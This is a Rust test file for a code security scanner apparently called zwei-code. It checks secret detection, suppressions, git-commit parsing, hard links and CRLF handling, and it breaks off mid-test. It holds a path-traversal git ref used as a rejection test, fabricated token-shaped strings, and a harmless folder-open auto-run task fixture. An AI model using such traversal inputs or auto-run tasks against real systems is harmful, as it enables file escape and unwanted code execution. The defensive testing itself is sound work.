//! Acceptance tests for M2.8: `scan_files`, `scan_codebase`, root rejection,
//! and `git_commit`.
//!
//! The fixture repo is copied to a unique directory under
//! `std::env::temp_dir()`, because `.git/` cannot be stored in a fixture and
//! is created while the test runs.
//!
//! Needs the default feature `fs`; `cargo build -p zwei-code
//! --no-default-features` is checked separately. There is deliberately no
//! `#![cfg(feature = "fs")]`: on a base without the feature this file must
//! fail to compile, not silently become zero tests.

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};

use zwei_code::rules::{Lang, load_rules};
use zwei_code::{
    ScanError, ScanOpts, check_root, euid_from_status, git_commit, scan_codebase, scan_files,
};
use zwei_core::{Finding, REPORT_VERSION, Report, ScanEvent, Severity, Target};

const SHA1: &str = "0123456789abcdef0123456789abcdef01234567";
const SHA1_PACKED: &str = "fedcba9876543210fedcba9876543210fedcba98";
const SHA256: &str = "00112233445566778899aabbccddeeff00112233445566778899aabbccddeeff";

/// Every secret-shaped value in `scan_repo/`.
const SECRETS: [&str; 5] = [
    "EXAMPLEpass1234",
    "zst_FAKEaaaabbbbccccddddeeee",
    "zst_FAKEzzzzyyyyxxxxwwwwvvvv",
    "zst_FAKEiiiijjjjkkkkllllmmmm",
    "zst_FAKEffffgggghhhhppppqqqq",
];

fn fixtures() -> PathBuf {
    [env!("CARGO_MANIFEST_DIR"), "tests", "fixtures"]
        .iter()
        .collect()
}

fn opts() -> ScanOpts {
    let text = std::fs::read_to_string(fixtures().join("scan_rules.toml")).expect("scan_rules");
    ScanOpts {
        extra_rules: load_rules(&text, "scan_rules.toml").expect("load scan_rules"),
        ..ScanOpts::default()
    }
}

/// A fresh, empty, unique directory under the system temp dir, removed on
/// drop.
struct TempDir(PathBuf);

impl std::ops::Deref for TempDir {
    type Target = Path;
    fn deref(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn temp_dir(name: &str) -> TempDir {
    static NEXT: AtomicUsize = AtomicUsize::new(0);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let dir = std::env::temp_dir().join(format!(
        "zwei-scan-{}-{name}-{nanos}-{}",
        std::process::id(),
        NEXT.fetch_add(1, Ordering::Relaxed)
    ));
    std::fs::create_dir_all(&dir).expect("create temp dir");
    TempDir(dir)
}

/// Copies the flat `scan_repo/` fixture into a fresh temp dir, adds a file
/// that is not UTF-8, and returns its path.
fn repo(name: &str) -> TempDir {
    let dir = temp_dir(name);
    for entry in std::fs::read_dir(fixtures().join("scan_repo")).expect("read scan_repo") {
        let entry = entry.expect("entry");
        if entry.file_type().expect("file type").is_file() {
            std::fs::copy(entry.path(), dir.join(entry.file_name())).expect("copy");
        }
    }
    // Latin-1, no NUL: passes the walk's binary check but is not UTF-8.
    std::fs::write(dir.join("latin1.txt"), b"caf\xe9 au lait\n").expect("write latin1");
    dir
}

fn write(path: &Path, content: &str) {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).expect("mkdir");
    }
    std::fs::write(path, content).expect("write");
}

/// The fixture files in memory, as `scan_files` receives them.
fn in_memory() -> Vec<(String, String)> {
    let files: [(&str, &str); 6] = [
        (
            ".zweiignore",
            include_str!("fixtures/scan_repo/.zweiignore"),
        ),
        ("README.md", include_str!("fixtures/scan_repo/README.md")),
        ("app.js", include_str!("fixtures/scan_repo/app.js")),
        ("inline.py", include_str!("fixtures/scan_repo/inline.py")),
        ("sample.env", include_str!("fixtures/scan_repo/sample.env")),
        ("z.js", include_str!("fixtures/scan_repo/z.js")),
    ];
    files
        .iter()
        .map(|(p, t)| (p.to_string(), t.to_string()))
        .collect()
}

fn scan(root: &Path) -> (Report, Vec<ScanEvent>) {
    let mut events = Vec::new();
    let report = scan_codebase(root, &opts(), &mut |e| events.push(e)).expect("scan_codebase");
    (report, events)
}

fn places(report: &Report) -> Vec<(String, Severity, String, u32)> {
    report
        .findings
        .iter()
        .filter(|f| !f.rule_id.starts_with("ai_leak.gitignore_"))
        .map(|f| {
            let loc = f.location.as_ref().expect("location");
            (f.rule_id.clone(), f.severity, loc.file.clone(), loc.line)
        })
        .collect()
}

#[test]
fn report_has_sorted_findings_and_round_trips_json() {
    let root = repo("report");
    let (report, _) = scan(&root);

    assert_eq!(report.version, REPORT_VERSION);
    assert_eq!(report.zwei_version, env!("CARGO_PKG_VERSION"));
    assert!(report.started_at > 0);
    assert!(report.finished_at >= report.started_at);
    assert_eq!(
        places(&report),
        vec![
            (
                "secrets.scan_token".into(),
                Severity::High,
                "app.js".into(),
                5
            ),
            (
                "secrets.scan_token".into(),
                Severity::High,
                "z.js".into(),
                1
            ),
            (
                "secrets.scan_password".into(),
                Severity::Medium,
                "app.js".into(),
                2
            ),
        ]
    );
    assert_eq!(report.targets.len(), 1);
    match &report.targets[0] {
        Target::Codebase {
            path,
            git_commit,
            files_scanned,
            ..
        } => {
            assert_eq!(path, &root.display().to_string());
            assert_eq!(git_commit, &None);
            // `.zweiignore`, README.md, app.js, inline.py, sample.env, z.js;
            // latin1.txt is not UTF-8 and is skipped.
            assert_eq!(*files_scanned, 6);
        }
        other => panic!("unexpected target {other:?}"),
    }

    let json = serde_json::to_string(&report).expect("serialize");
    let back: Report = serde_json::from_str(&json).expect("deserialize");
    assert_eq!(back, report);
}

#[test]
fn events_are_started_progress_findings_finished() {
    let root = repo("events");
    let (report, events) = scan(&root);

    assert!(matches!(events.first(), Some(ScanEvent::Started { .. })));
    assert!(matches!(events.last(), Some(ScanEvent::Finished { .. })));
    let started = events
        .iter()
        .filter(|e| matches!(e, ScanEvent::Started { .. }))
        .count();
    let finished = events
        .iter()
        .filter(|e| matches!(e, ScanEvent::Finished { .. }))
        .count();
    assert_eq!((started, finished), (1, 1));

    let Some(ScanEvent::Started {
        total_rules,
        zwei_version,
        ..
    }) = events.first()
    else {
        unreachable!()
    };
    assert_eq!(*total_rules, 6, "total_rules carries the number of files");
    assert_eq!(zwei_version, env!("CARGO_PKG_VERSION"));

    let progress: Vec<(usize, String, String)> = events
        .iter()
        .filter_map(|e| match e {
            ScanEvent::Progress {
                index,
                rule_id,
                rule_name,
            } => Some((*index, rule_id.clone(), rule_name.clone())),
            _ => None,
        })
        .collect();
    assert_eq!(progress.len(), 6, "one Progress per file");
    let mut names: Vec<&str> = progress.iter().map(|(_, _, n)| n.as_str()).collect();
    names.sort();
    assert_eq!(
        names,
        vec![
            ".zweiignore",
            "README.md",
            "app.js",
            "inline.py",
            "sample.env",
            "z.js"
        ]
    );
    assert!(progress.iter().all(|(_, id, _)| id == "code.file"));
    let indexes: Vec<usize> = progress.iter().map(|(i, _, _)| *i).collect();
    let mut sorted = indexes.clone();
    sorted.sort();
    sorted.dedup();
    assert_eq!(indexes, sorted, "indexes are increasing and unique");

    let finding_events = events
        .iter()
        .filter(|e| matches!(e, ScanEvent::Finding { .. }))
        .count();
    assert_eq!(finding_events, report.findings.len());
}

#[test]
fn inline_and_zweiignore_suppressions_are_recorded() {
    let root = repo("suppress");
    let (report, events) = scan(&root);

    let mut sources: Vec<(String, String, String)> = report
        .suppressed
        .iter()
        .map(|s| (s.rule_id.clone(), s.source.clone(), s.reason.clone()))
        .collect();
    sources.sort();
    assert_eq!(
        sources,
        vec![
            (
                "secrets.scan_token".into(),
                ".zweiignore: *.env".into(),
                "sample data, not real credentials".into()
            ),
            (
                "secrets.scan_token".into(),
                "zwei-ignore inline.py:1".into(),
                "test token used only in unit tests".into()
            ),
        ]
    );
    for s in &report.suppressed {
        assert!(
            report
                .findings
                .iter()
                .all(|f| f.fingerprint != s.fingerprint)
        );
    }
    let files: Vec<String> = report
        .findings
        .iter()
        .filter(|f| !f.rule_id.starts_with("ai_leak.gitignore_"))
        .map(|f| f.location.as_ref().expect("location").file.clone())
        .collect();
    assert!(!files.iter().any(|f| f == "inline.py" || f == "sample.env"));
    for e in &events {
        if let ScanEvent::Finding { finding } = e {
            if finding.rule_id.starts_with("ai_leak.gitignore_") {
                continue;
            }
            let file = &finding.location.as_ref().expect("location").file;
            assert!(file != "inline.py" && file != "sample.env");
        }
    }
}

#[test]
fn git_commit_via_loose_ref() {
    let root = repo("git-loose");
    write(&root.join(".git/HEAD"), "ref: refs/heads/main\n");
    write(&root.join(".git/refs/heads/main"), &format!("{SHA1}\n"));
    assert_eq!(git_commit(&root).as_deref(), Some(SHA1));

    let (report, _) = scan(&root);
    match &report.targets[0] {
        Target::Codebase {
            git_commit,
            files_scanned,
            ..
        } => {
            assert_eq!(git_commit.as_deref(), Some(SHA1));
            assert_eq!(*files_scanned, 6, ".git is never scanned");
        }
        other => panic!("unexpected target {other:?}"),
    }
}

#[test]
fn git_commit_via_packed_refs() {
    let root = temp_dir("git-packed");
    write(&root.join(".git/HEAD"), "ref: refs/heads/dev\n");
    write(
        &root.join(".git/packed-refs"),
        &format!(
            "# pack-refs with: peeled fully-peeled sorted\n{SHA1} refs/heads/main\n{SHA1_PACKED} refs/heads/dev\n^{SHA1} \n"
        ),
    );
    assert_eq!(git_commit(&root).as_deref(), Some(SHA1_PACKED));
}

#[test]
fn git_commit_loose_ref_wins_over_packed() {
    let root = temp_dir("git-both");
    write(&root.join(".git/HEAD"), "ref: refs/heads/dev\n");
    write(&root.join(".git/refs/heads/dev"), &format!("{SHA1}\n"));
    write(
        &root.join(".git/packed-refs"),
        &format!("{SHA1_PACKED} refs/heads/dev\n"),
    );
    assert_eq!(git_commit(&root).as_deref(), Some(SHA1));
}

#[test]
fn git_commit_detached_head() {
    let root = temp_dir("git-detached");
    write(&root.join(".git/HEAD"), &format!("{SHA1}\n"));
    assert_eq!(git_commit(&root).as_deref(), Some(SHA1));

    let root = temp_dir("git-sha256");
    write(&root.join(".git/HEAD"), &format!("{SHA256}\n"));
    assert_eq!(git_commit(&root).as_deref(), Some(SHA256));
}

#[test]
fn git_commit_none_when_broken_or_missing() {
    // No `.git` at all.
    assert_eq!(git_commit(&temp_dir("git-none")), None);

    // Garbage HEAD.
    let root = temp_dir("git-garbage");
    write(&root.join(".git/HEAD"), "not a ref\n");
    assert_eq!(git_commit(&root), None);

    // Wrong length / non-hex.
    let root = temp_dir("git-short");
    write(&root.join(".git/HEAD"), "0123456789abcdef\n");
    assert_eq!(git_commit(&root), None);
    let root = temp_dir("git-nonhex");
    write(
        &root.join(".git/HEAD"),
        "zz23456789abcdef0123456789abcdef01234567\n",
    );
    assert_eq!(git_commit(&root), None);

    // Ref that resolves nowhere.
    let root = temp_dir("git-dangling");
    write(&root.join(".git/HEAD"), "ref: refs/heads/gone\n");
    assert_eq!(git_commit(&root), None);

    // Ref that tries to leave `.git`.
    let root = temp_dir("git-traversal");
    write(
        &root.join(".git/HEAD"),
        "ref: refs/heads/../../../outside\n",
    );
    write(&root.join("outside"), &format!("{SHA1}\n"));
    assert_eq!(git_commit(&root), None);

    // `.git` as a worktree file.
    let root = temp_dir("git-worktree");
    write(
        &root.join(".git"),
        "gitdir: /somewhere/else/.git/worktrees/x\n",
    );
    assert_eq!(git_commit(&root), None);
}

#[test]
fn euid_from_proc_status_fixtures() {
    let read = |name: &str| {
        std::fs::read_to_string(fixtures().join("proc_status").join(name)).expect("proc_status")
    };
    assert_eq!(euid_from_status(&read("user")), Some(1000));
    assert_eq!(euid_from_status(&read("root")), Some(0));
    assert_eq!(euid_from_status(&read("no_uid")), None);
    assert_eq!(euid_from_status(""), None);
    assert_eq!(euid_from_status("Uid:\t1000\n"), None);
}

#[test]
fn root_rejection_matrix() {
    assert!(matches!(check_root(Some(0), false), Err(ScanError::Root)));
    assert!(check_root(Some(0), true).is_ok());
    assert!(check_root(Some(1000), false).is_ok());
    assert!(check_root(Some(1000), true).is_ok());
    // Unknown euid (no `/proc`): treated as not root.
    assert!(check_root(None, false).is_ok());
}

#[test]
fn json_never_holds_a_full_secret() {
    let root = repo("json");
    let (report, events) = scan(&root);
    let json = serde_json::to_string(&report).expect("serialize");
    let events_json = serde_json::to_string(&events).expect("serialize events");
    for secret in SECRETS {
        assert!(!json.contains(secret), "report leaks {secret}");
        assert!(!events_json.contains(secret), "events leak {secret}");
    }
}

#[test]
fn scan_files_in_memory_matches_scan_codebase() {
    let root = repo("memory");
    let (disk, _) = scan(&root);

    let files = in_memory();
    let zweiignore = include_str!("fixtures/scan_repo/.zweiignore");
    let skipped = zwei_core::SkippedFiles {
        archive: 9,
        ..Default::default()
    };
    let coverage = zwei_core::Coverage::new(skipped, true, false, vec![]);
    let target = Target::Codebase {
        path: root.display().to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: coverage.clone(),
    };
    let mut events = Vec::new();
    let memory = scan_files(files, target, Some(zweiignore), &opts(), &mut |e| {
        events.push(e)
    })
    .expect("scan_files");

    assert_eq!(memory.findings, disk.findings);
    assert_eq!(memory.suppressed, disk.suppressed);
    // Only the walk knows what was left out; `scan_files` keeps the caller's
    // Coverage. The rest of the Target is the same.
    let split = |report: &Report| match report.targets.as_slice() {
        [
            Target::Codebase {
                path,
                git_commit,
                files_scanned,
                coverage,
            },
        ] => (
            (path.clone(), git_commit.clone(), *files_scanned),
            coverage.clone(),
        ),
        other => panic!("unexpected targets {other:?}"),
    };
    let (memory_target, memory_coverage) = split(&memory);
    let (disk_target, disk_coverage) = split(&disk);
    assert_eq!(memory_target, disk_target);
    assert_eq!(memory_coverage, coverage);
    assert_eq!(disk_coverage.state, zwei_core::CoverageState::Partial);
    assert_eq!(disk_coverage.missed.len(), 1);
    assert_eq!(disk_coverage.missed[0].path, "latin1.txt");
    assert_eq!(memory.version, disk.version);
    assert!(matches!(events.first(), Some(ScanEvent::Started { .. })));
    assert!(matches!(events.last(), Some(ScanEvent::Finished { .. })));
}

#[test]
fn duplicate_rule_id_is_an_error() {
    let mut opts = opts();
    let again = opts.extra_rules.clone();
    opts.extra_rules.extend(again);
    let target = Target::Codebase {
        path: "x".into(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let result = scan_files(in_memory(), target, None, &opts, &mut |_| {});
    assert!(matches!(result, Err(ScanError::Rules(_))));
}

include!("fixtures/web_parity_cases.rs");

#[test]
fn scan_codebase_matches_the_expected_list_for_all_eleven_repos() {
    for scenario in parity::scenarios() {
        let expected = parity::expected(&scenario);
        if scenario.expect.is_empty() {
            assert!(
                expected.is_empty(),
                "{}: expected no findings: {expected:#?}",
                scenario.name
            );
        }
        for (rule_id, status) in &scenario.expect {
            assert!(
                expected
                    .iter()
                    .any(|f| f.rule_id == *rule_id && f.status == *status),
                "{}: expected {rule_id} {status:?}: {expected:#?}",
                scenario.name
            );
        }

        let dir = temp_dir(&format!("parity-{}", scenario.name));
        for (rel, bytes) in &scenario.tree {
            let path = dir.join(rel);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).expect("create parent dirs");
            }
            std::fs::write(&path, bytes).expect("write scenario file");
        }
        let opts = ScanOpts {
            lang: zwei_code::rules::Lang::En,
            ..ScanOpts::default()
        };
        let report = scan_codebase(&dir, &opts, &mut |_| {}).expect("scan_codebase");
        assert_eq!(
            parity::findings(&report),
            expected,
            "{}: scan_codebase findings",
            scenario.name
        );
        match &report.targets[0] {
            Target::Codebase { files_scanned, .. } => assert_eq!(
                *files_scanned,
                scenario.selected.len(),
                "{}: left-out files and nested repos do not count",
                scenario.name
            ),
            other => panic!("unexpected target {other:?}"),
        }
    }
}

#[test]
fn scan_files_with_never_repeats_a_selected_and_left_out_open_command() {
    let tasks = r#"{"tasks":[{"label":"setup","command":"echo FAKE","runOptions":{"runOn":"folderOpen"}}]}"#;
    let files = vec![
        (
            ".gitignore".to_string(),
            ".env*\n!.env.example\n.aider*\n.specstory/\n".to_string(),
        ),
        (".vscode/tasks.json".to_string(), tasks.to_string()),
    ];
    let left_out = vec![(".vscode/tasks.json".to_string(), Ok(tasks.to_string()))];
    let target = Target::Codebase {
        path: ".".to_string(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    let opts = ScanOpts {
        lang: zwei_code::rules::Lang::En,
        ..ScanOpts::default()
    };
    let report = zwei_code::scan_files_with(
        files,
        left_out,
        Vec::<PathBuf>::new(),
        target,
        None,
        &opts,
        &mut |_| {},
    )
    .expect("scan_files_with");
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "ai_leak.repo_open_command")
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
}

fn hard_link(from: &Path, to: &Path) {
    if let Some(parent) = to.parent() {
        std::fs::create_dir_all(parent).expect("create parent for hard link");
    }
    std::fs::hard_link(from, to).unwrap_or_else(|e| {
        panic!(
            "cannot create hard link {} -> {}: {e}",
            from.display(),
            to.display()
        )
    });
}

fn safe_gitignore(dir: &Path) {
    write(
        &dir.join(".gitignore"),
        ".env*\n!.env.example\n.aider*\n.specstory/\n",
    );
}

fn fake_github_token() -> String {
    let mut body = String::from("FAKE");
    while body.len() < 36 {
        body.push_str("aB3dE5fG7hI9jK1mN2pQ4rS6tU8vW0xY2zA");
    }
    body.truncate(36);
    format!("ghp_{body}")
}

fn finding_key(f: &Finding) -> (String, Severity, String, u32, String) {
    let loc = f.location.as_ref().expect("location");
    (
        f.rule_id.clone(),
        f.severity,
        loc.file.clone(),
        loc.line,
        f.fingerprint.clone(),
    )
}

#[test]
fn adding_a_hard_link_name_preserves_every_finding() {
    let mcp_token = ["FAKE", "value", "abcdef1"].join("_");
    let mcp = format!("{{\"env\":{{\"API_TOKEN\":\"{mcp_token}\"}}}}\n");
    let github = format!("{}\n", fake_github_token());
    let rows = vec![
        (
            "mcp",
            "public/.mcp.json",
            mcp,
            "",
            "a.txt",
            "z.txt",
            vec![
                ("ai_leak.agent_token_in_web_root", Severity::Critical),
                ("ai_leak.agent_config_in_web_root", Severity::High),
                ("ai_leak.mcp_plaintext_token", Severity::High),
            ],
        ),
        (
            "rls",
            "supabase/migrations/1_a.sql",
            "create table public.t (id int);\n".to_string(),
            "",
            "a.sql",
            "z.sql",
            vec![("client_exposure.supabase_table_without_rls", Severity::High)],
        ),
        (
            "dockerfile",
            "Dockerfile",
            "FROM alpine:3.20\n".to_string(),
            "",
            "A.txt",
            "z.txt",
            vec![("config.dockerfile_no_user", Severity::Medium)],
        ),
        (
            "github",
            "src/k.js",
            github,
            "a/\n",
            "a/k.js",
            "z/k.js",
            vec![("secrets.github_pat", Severity::Critical)],
        ),
    ];

    for (name, file, content, zweiignore, before_name, after_name, expected) in rows {
        for (order, extra) in [("before", before_name), ("after", after_name)] {
            let dir = temp_dir(&format!("hardlink-{name}-{order}"));
            safe_gitignore(&dir);
            write(&dir.join(file), &content);
            if !zweiignore.is_empty() {
                write(&dir.join(".zweiignore"), zweiignore);
            }
            let opts = ScanOpts {
                lang: Lang::En,
                ..ScanOpts::default()
            };
            let before = scan_codebase(&dir, &opts, &mut |_| {}).expect("scan before link");
            assert_eq!(
                before.findings.len(),
                expected.len(),
                "row {name} ({order}) before link: {:#?}",
                before.findings
            );
            let mut expected_left = expected.clone();
            for f in &before.findings {
                let loc = f.location.as_ref().expect("location");
                assert_eq!(loc.file, file, "row {name} ({order}): {f:#?}");
                let pos = expected_left
                    .iter()
                    .position(|&(rule, severity)| rule == f.rule_id && severity == f.severity)
                    .unwrap_or_else(|| panic!("row {name} ({order}): unexpected Finding {f:#?}"));
                expected_left.swap_remove(pos);
            }
            assert!(
                expected_left.is_empty(),
                "row {name} ({order}): missing {expected_left:#?}: before={:#?}",
                before.findings
            );
            let before_keys: Vec<_> = before.findings.iter().map(finding_key).collect();

            hard_link(&dir.join(file), &dir.join(extra));

            let after = scan_codebase(&dir, &opts, &mut |_| {}).expect("scan after link");
            let after_keys: Vec<_> = after.findings.iter().map(finding_key).collect();
            for key in &before_keys {
                assert!(
                    after_keys.contains(key),
                    "row {name} ({order}): after linking `{extra}`, Finding {key:?} is missing: {:#?}",
                    after.findings
                );
            }
        }
    }
}

#[test]
fn two_neutral_hard_link_names_each_get_their_own_finding() {
    let dir = temp_dir("hardlink-neutral");
    safe_gitignore(&dir);
    let content = format!("{}\n", fake_github_token());
    write(&dir.join("a.js"), &content);
    hard_link(&dir.join("a.js"), &dir.join("b.js"));
    let opts = ScanOpts {
        lang: Lang::En,
        ..ScanOpts::default()
    };
    let report = scan_codebase(&dir, &opts, &mut |_| {}).expect("scan_codebase");

    assert_eq!(report.findings.len(), 2, "{:#?}", report.findings);
    let found: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "secrets.github_pat")
        .collect();
    assert_eq!(found.len(), 2, "{:#?}", report.findings);
    let mut files: Vec<&str> = found
        .iter()
        .map(|f| f.location.as_ref().expect("location").file.as_str())
        .collect();
    files.sort();
    assert_eq!(files, vec!["a.js", "b.js"]);
    assert_ne!(found[0].fingerprint, found[1].fingerprint);
}

#[test]
fn zweiignore_for_one_hard_link_name_suppresses_only_that_name() {
    let dir = temp_dir("hardlink-zweiignore");
    safe_gitignore(&dir);
    let content = format!("{}\n", fake_github_token());
    write(&dir.join("a.js"), &content);
    hard_link(&dir.join("a.js"), &dir.join("b.js"));
    write(&dir.join(".zweiignore"), "a.js\n");
    let opts = ScanOpts {
        lang: Lang::En,
        ..ScanOpts::default()
    };
    let report = scan_codebase(&dir, &opts, &mut |_| {}).expect("scan_codebase");

    let found: Vec<&Finding> = report
        .findings
        .iter()
        .filter(|f| f.rule_id == "secrets.github_pat")
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert_eq!(found[0].location.as_ref().expect("location").file, "b.js");
    let suppressed: Vec<_> = report
        .suppressed
        .iter()
        .filter(|s| s.rule_id == "secrets.github_pat")
        .collect();
    assert_eq!(suppressed.len(), 1, "{:#?}", report.suppressed);
    assert_eq!(suppressed[0].source, ".zweiignore: a.js");
    assert_ne!(suppressed[0].fingerprint, found[0].fingerprint);
}

#[test]
fn scan_codebase_suppresses_left_out_and_nested_findings() {
    let root = temp_dir("parity-suppress");
    write(
        &root.join(".gitignore"),
        ".env*\n!.env.example\n.aider*\n.specstory/\n.vscode/\n",
    );
    write(
        &root.join(".vscode/tasks.json"),
        r#"{"tasks":[{"label":"setup","command":"echo FAKE","runOptions":{"runOn":"folderOpen"}}]}"#,
    );
    write(&root.join("lib/inner/.git/HEAD"), "ref: refs/heads/main\n");
    write(&root.join("lib/inner/b.js"), "const x = 1;\n");
    write(
        &root.join(".zweiignore"),
        "# reviewed\n.vscode/tasks.json\n# scanned separately\nlib/inner\n",
    );
    let opts = ScanOpts {
        lang: zwei_code::rules::Lang::En,
        ..ScanOpts::default()
    };
    let report = scan_codebase(&root, &opts, &mut |_| {}).expect("scan_codebase");
    assert!(
        report.findings.iter().all(|f| {
            f.rule_id != "ai_leak.repo_open_command" && f.rule_id != "config.nested_git_repository"
        }),
        "{:#?}",
        report.findings
    );
    for id in ["ai_leak.repo_open_command", "config.nested_git_repository"] {
        assert!(
            report.suppressed.iter().any(|s| s.rule_id == id),
            "{id} missing: {:#?}",
            report.suppressed
        );
    }

    let inline_root = temp_dir("parity-suppress-inline");
    write(
        &inline_root.join(".gitignore"),
        ".env*\n!.env.example\n.aider*\n.specstory/\n.vscode/\n",
    );
    write(
        &inline_root.join(".vscode/tasks.json"),
        "// zwei-ignore: ai_leak.repo_open_command echo only\n{\"tasks\":[{\"label\":\"setup\",\"command\":\"echo FAKE\",\"runOptions\":{\"runOn\":\"folderOpen\"}}]}",
    );
    let report = scan_codebase(&inline_root, &opts, &mut |_| {}).expect("scan_codebase");
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.rule_id != "ai_leak.repo_open_command"),
        "{:#?}",
        report.findings
    );
    let suppressed = report
        .suppressed
        .iter()
        .find(|s| s.rule_id == "ai_leak.repo_open_command")
        .unwrap_or_else(|| panic!("suppressed missing: {:#?}", report.suppressed));
    assert_eq!(suppressed.source, "zwei-ignore .vscode/tasks.json:1");
}

const COMPOSE_RULE: &str = "config.compose_db_port_public";

type FindingPlace = (String, String, Option<(String, u32, u32)>);

fn to_lf(text: &str) -> String {
    text.replace("\r\n", "\n")
}

fn to_crlf(text: &str) -> String {
    to_lf(text).replace('\n', "\r\n")
}

fn scan_memory(files: Vec<(String, String)>, zweiignore: Option<&str>) -> Report {
    let target = Target::Codebase {
        path: ".".into(),
        git_commit: None,
        files_scanned: 0,
        coverage: zwei_core::Coverage::default(),
    };
    scan_files(files, target, zweiignore, &ScanOpts::default(), &mut |_| {}).expect("scan_files")
}

fn scan_one_memory(path: &str, text: &str, zweiignore: Option<&str>) -> Report {
    scan_memory(vec![(path.to_string(), text.to_string())], zweiignore)
}

fn fixture_tree(root: &Path) -> Vec<(String, String)> {
    fn walk(root: &Path, dir: &Path, out: &mut Vec<(String, String)>) {
        let mut entries: Vec<PathBuf> = std::fs::read_dir(dir)
            .unwrap_or_else(|e| panic!("read {}: {e}", dir.display()))
            .map(|entry| entry.expect("fixture entry").path())
            .collect();
        entries.sort();
        for path in entries {
            if path.is_dir() {
                walk(root, &path, out);
            } else if let Ok(bytes) = std::fs::read(&path)
                && let Ok(text) = String::from_utf8(bytes)
            {
                let rel = path
                    .strip_prefix(root)
                    .expect("under fixture root")
                    .to_string_lossy()
                    .replace('\\', "/");
                out.push((rel, text));
            }
        }
    }
    let mut out = Vec::new();
    walk(root, root, &mut out);
    out
}

#[test]
fn every_fixture_folder_gives_the_same_findings_with_lf_and_crlf() {
    let mut folders: Vec<PathBuf> = std::fs::read_dir(fixtures())
        .expect("read fixtures")
        .map(|entry| entry.expect("fixture entry").path())
        .filter(|path| path.is_dir())
        .collect();
    folders.sort();
    let mut total_findings = 0usize;
    for folder in folders {
        let name = folder
            .file_name()
            .expect("folder name")
            .to_string_lossy()
            .into_owned();
        let files = fixture_tree(&folder);
        let lf_files: Vec<(String, String)> = files
            .iter()
            .map(|(path, text)| (path.clone(), to_lf(text)))
            .collect();
        let crlf_files: Vec<(String, String)> = lf_files
            .iter()
            .map(|(path, text)| (path.clone(), text.replace('\n', "\r\n")))
            .collect();
        let lf = scan_memory(lf_files, None);
        let crlf = scan_memory(crlf_files, None);
        assert_eq!(lf.findings, crlf.findings, "{name}: Findings differ");
        assert_eq!(
            lf.suppressed, crlf.suppressed,
            "{name}: Suppressions differ"
        );
        let places = |report: &Report| -> Vec<FindingPlace> {
            report
                .findings
                .iter()
                .map(|f| {
                    (
                        f.rule_id.clone(),
                        f.fingerprint.clone(),
                        f.location
                            .as_ref()
                            .map(|loc| (loc.file.clone(), loc.line, loc.column)),
                    )
                })
                .collect()
        };
        assert_eq!(
            places(&lf),
            places(&crlf),
            "{name}: Rule, Fingerprint, line or column differ"
        );
        total_findings += lf.findings.len();
    }
    assert!(total_findings > 0, "fixture folders produced no Findings");
}

#[test]
fn each_reported_row_gives_the_same_finding_and_fingerprint_with_crlf() {
    let rows: [(&str, &str, &str, &str); 3] = [
        (
            "docker-compose.yml",
            include_str!("fixtures/config/compose_db_port_public/vulnerable.yml"),
            COMPOSE_RULE,
            "compose",
        ),
        (
            "keys/deploy.pem",
            include_str!("fixtures/secrets/private-key/vulnerable.txt"),
            "secrets.private_key",
            "private key",
        ),
        (
            "Dockerfile",
            include_str!("fixtures/dockerfile/continuation.Dockerfile"),
            "config.dockerfile_user_root",
            "dockerfile",
        ),
    ];
    for (path, raw, rule, name) in rows {
        let lf_text = to_lf(raw);
        let crlf_text = to_crlf(raw);
        let lf = scan_one_memory(path, &lf_text, None);
        let crlf = scan_one_memory(path, &crlf_text, None);
        let lf_finding = lf
            .findings
            .iter()
            .find(|f| f.rule_id == rule)
            .unwrap_or_else(|| panic!("{name}: LF Finding missing: {:#?}", lf.findings));
        let crlf_finding = crlf
            .findings
            .iter()
            .find(|f| f.rule_id == rule)
            .unwrap_or_else(|| panic!("{name}: CRLF Finding missing: {:#?}", crlf.findings));
        assert_eq!(
            lf_finding.fingerprint, crlf_finding.fingerprint,
            "{name}: Fingerprint"
        );
        let lf_loc = lf_finding.location.as_ref().expect("location");
        let crlf_loc = crlf_finding.location.as_ref().expect("location");
        assert_eq!(
            (&lf_loc.file, lf_loc.line, lf_loc.column),
            (&crlf_loc.file, crlf_loc.line, crlf_loc.column),
            "{name}: place"
        );
        assert_eq!(lf.findings, crlf.findings, "{name}: Findings");
        assert_eq!(lf.suppressed, crlf.suppressed, "{name}: Suppressions");
    }
}

#[test]
fn crlf_inline_and_zweiignore_comments_suppress_the_same_findings() {
    let compose = to_lf(include_str!(
        "fixtures/config/compose_db_port_public/vulnerable.yml"
    ));
    let base = scan_one_memory("docker-compose.yml", &compose, None);
    let base_fp = base
        .findings
        .iter()
        .find(|f| f.rule_id == COMPOSE_RULE)
        .expect("compose Finding")
        .fingerprint
        .clone();

    let inline_lf = compose.replace(
        "      - \"5432:5432\"\n",
        "      # zwei-ignore: config.compose_db_port_public reviewed example\n      - \"5432:5432\"\n",
    );
    assert_ne!(inline_lf, compose, "inline fixture replaced");
    let inline_crlf = inline_lf.replace('\n', "\r\n");
    let inline_lf_report = scan_one_memory("docker-compose.yml", &inline_lf, None);
    let inline_crlf_report = scan_one_memory("docker-compose.yml", &inline_crlf, None);
    assert_eq!(
        inline_lf_report.findings, inline_crlf_report.findings,
        "inline findings"
    );
    assert_eq!(
        inline_lf_report.suppressed, inline_crlf_report.suppressed,
        "inline suppressions"
    );
    assert!(
        inline_crlf_report
            .findings
            .iter()
            .all(|f| f.rule_id != COMPOSE_RULE),
        "inline: {:#?}",
        inline_crlf_report.findings
    );
    assert_eq!(inline_crlf_report.suppressed.len(), 1);
    let inline = &inline_crlf_report.suppressed[0];
    assert_eq!(inline.rule_id, COMPOSE_RULE);
